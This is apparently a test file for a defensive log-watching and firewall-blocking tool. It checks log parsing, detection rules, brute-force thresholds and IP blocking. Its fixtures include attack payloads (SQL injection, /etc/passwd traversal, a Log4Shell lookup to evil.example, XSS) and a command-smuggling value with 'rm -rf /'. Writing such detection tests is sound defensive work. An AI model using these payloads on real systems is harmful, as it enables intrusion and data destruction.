import assert from "node:assert/strict";
import { appendFileSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { Blocker, blockCommands, inCidr } from "../src/blocker.js";
import { Detector, FileTailer, parseLine } from "../src/logs.js";

const tmp = () => mkdtempSync(join(tmpdir(), "hg-test-"));
const access = (ip: string, path: string, status = 200, ua = "Mozilla/5.0") =>
  `${ip} - - [15/Dec/2026:10:00:00 +0000] "GET ${path} HTTP/1.1" ${status} 123 "-" "${ua}"`;

test("parses access, auth and JSON log lines", () => {
  const a = parseLine(access("203.0.113.9", "/index.html"), "nginx")!;
  assert.deepEqual([a.ip, a.method, a.path, a.status], ["203.0.113.9", "GET", "/index.html", 200]);
  const s = parseLine("Dec 15 10:00:01 host sshd[123]: Failed password for invalid user admin from 198.51.100.7 port 50000 ssh2", "auth")!;
  assert.deepEqual([s.ip, s.user, s.authFailure], ["198.51.100.7", "admin", true]);
  const j = parseLine('{"remote_addr":"2001:db8::1","url":"/x","status":404}', "app")!;
  assert.deepEqual([j.ip, j.path, j.status], ["2001:db8::1", "/x", 404]);
});

test("detects attack payloads, including URL-encoded ones", () => {
  const d = new Detector();
  const cases: [string, string, string?][] = [
    ["/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users", "sqli"],
    ["/../../../../etc/passwd", "path-traversal"],
    ["/?x=${jndi:ldap://evil.example/a}", "log4shell"],
    ["/.env", "sensitive-probe"],
    ["/q?<script>alert(1)</script>", "xss"],
    ["/", "scanner", "sqlmap/1.7"],
  ];
  for (const [path, rule, ua] of cases) {
    const r = d.inspect(parseLine(access("203.0.113." + rule.length, path, 404, ua), "nginx")!);
    assert.equal(r[0]?.rule, rule, path);
  }
  assert.equal(d.inspect(parseLine(access("203.0.113.50", "/blog/union-station-select-menu"), "nginx")!).length, 0);
});

test("blocks after repeated payloads and on critical ones", () => {
  const d = new Detector({ signature_block_threshold: 3 });
  const hit = () => d.inspect(parseLine(access("203.0.113.1", "/.git/config", 404), "nginx")!)[0]!;
  assert.equal(hit().block, false);
  assert.equal(hit().block, false);
  assert.equal(hit().block, true);
  assert.equal(d.inspect(parseLine(access("203.0.113.2", "/${jndi:ldap://x}"), "n")!)[0]!.block, true);
});

test("password guessing fires once at the threshold, inside the window", () => {
  let now = 0;
  const d = new Detector({ bruteforce_threshold: 5, now: () => now });
  const line = "sshd[1]: Failed password for root from 198.51.100.7 port 1 ssh2";
  const fired: string[] = [];
  for (let i = 0; i < 8; i++) {
    for (const x of d.inspect(parseLine(line, "auth")!)) fired.push(x.rule);
    now += 1000;
  }
  assert.deepEqual(fired, ["bruteforce"]);
  now += 10 * 60_000;
  for (let i = 0; i < 4; i++) assert.equal(d.inspect(parseLine(line, "auth")!).length, 0);
});

test("tailer follows appends and survives truncation", () => {
  const f = join(tmp(), "access.log");
  writeFileSync(f, "old line\n");
  const seen: string[] = [];
  const t = new FileTailer(f, (l) => seen.push(l), { intervalMs: 60_000 });
  t.start();
  appendFileSync(f, "one\ntw");
  t.poll();
  appendFileSync(f, "o\n");
  t.poll();
  writeFileSync(f, "after rotate\n");
  t.poll();
  t.stop();
  assert.deepEqual(seen, ["one", "two", "after rotate"]);
});

test("CIDR matching for IPv4 and IPv6", () => {
  assert.ok(inCidr("10.1.2.3", "10.0.0.0/8"));
  assert.ok(!inCidr("11.1.2.3", "10.0.0.0/8"));
  assert.ok(inCidr("192.168.1.9", "192.168.1.9"));
  assert.ok(inCidr("2001:db8::5", "2001:db8::/32"));
  assert.ok(!inCidr("2001:db9::5", "2001:db8::/32"));
  assert.ok(inCidr("::ffff:10.0.0.1", "10.0.0.0/8"));
  assert.ok(inCidr("fe80::1", "fe80::/10"));
});

test("blocker: dry run, enforce, protections and expiry", async () => {
  const dir = tmp();
  const ran: string[][] = [];
  let now = 1_000_000;
  const runner = async (argv: string[]) => {
    ran.push(argv);
    return { ok: true };
  };
  const dry = new Blocker(join(dir, "dry.json"), { mode: "dry_run" }, runner);
  assert.equal((await dry.block("203.0.113.9", "test")).status, "would_block");
  assert.equal(ran.length, 0);

  const b = new Blocker(join(dir, "b.json"), { mode: "enforce", backend: "iptables", duration_minutes: 30, allowlist: ["198.51.100.0/24"] }, runner, () => now);
  assert.equal((await b.block("127.0.0.1", "x")).status, "skipped");
  assert.equal((await b.block("192.168.1.4", "x")).status, "skipped");
  assert.equal((await b.block("198.51.100.20", "x")).status, "skipped");
  assert.equal((await b.block("1.2.3.4; rm -rf /", "x")).status, "skipped");
  const r = await b.block("203.0.113.9", "bruteforce");
  assert.equal(r.status, "blocked");
  assert.deepEqual(ran[0], ["iptables", "-I", "INPUT", "-s", "203.0.113.9", "-j", "DROP", "-m", "comment", "--comment", "sentinel"]);
  assert.equal((await b.block("203.0.113.9", "again")).status, "already");
  now += 31 * 60_000;
  assert.deepEqual(await b.sweep(), ["203.0.113.9"]);
  assert.equal(ran[1]![1], "-D");
  assert.equal(b.list().length, 0);

  const off = new Blocker(join(dir, "off.json"), {}, runner);
  assert.equal((await off.block("203.0.113.9", "x")).status, "off");
});

test("firewall commands per backend never go through a shell", () => {
  assert.equal(blockCommands("ip6tables" as never === undefined ? "iptables" : "iptables", "2001:db8::1").block[0], "ip6tables");
  assert.deepEqual(blockCommands("windows", "203.0.113.9").block.slice(0, 5), ["netsh", "advfirewall", "firewall", "add", "rule"]);
  assert.deepEqual(blockCommands("pf", "203.0.113.9").unblock, ["pfctl", "-t", "sentinel", "-T", "delete", "203.0.113.9"]);
  assert.deepEqual(blockCommands("command", "203.0.113.9", { block: ["fw", "add", "{ip}"], unblock: ["fw", "rm", "{ip}"] }).block, ["fw", "add", "203.0.113.9"]);
});

test("Falco JSON alerts become detections without IP blocking", () => {
  const d = new Detector();
  const crit = parseLine('{"output":"Shell spawned in container (user=root container=web)","priority":"Critical","rule":"Terminal shell in container","time":"2026-12-15T10:00:00Z"}', "falco");
  const [x] = d.inspect(crit!);
  assert.equal(x!.rule, "falco.terminal-shell-in-container");
  assert.equal(x!.severity, "critical");
  assert.equal(x!.block, false);
  assert.deepEqual(d.inspect(parseLine('{"output":"x","priority":"Notice","rule":"Some info"}', "falco")!), []);
});
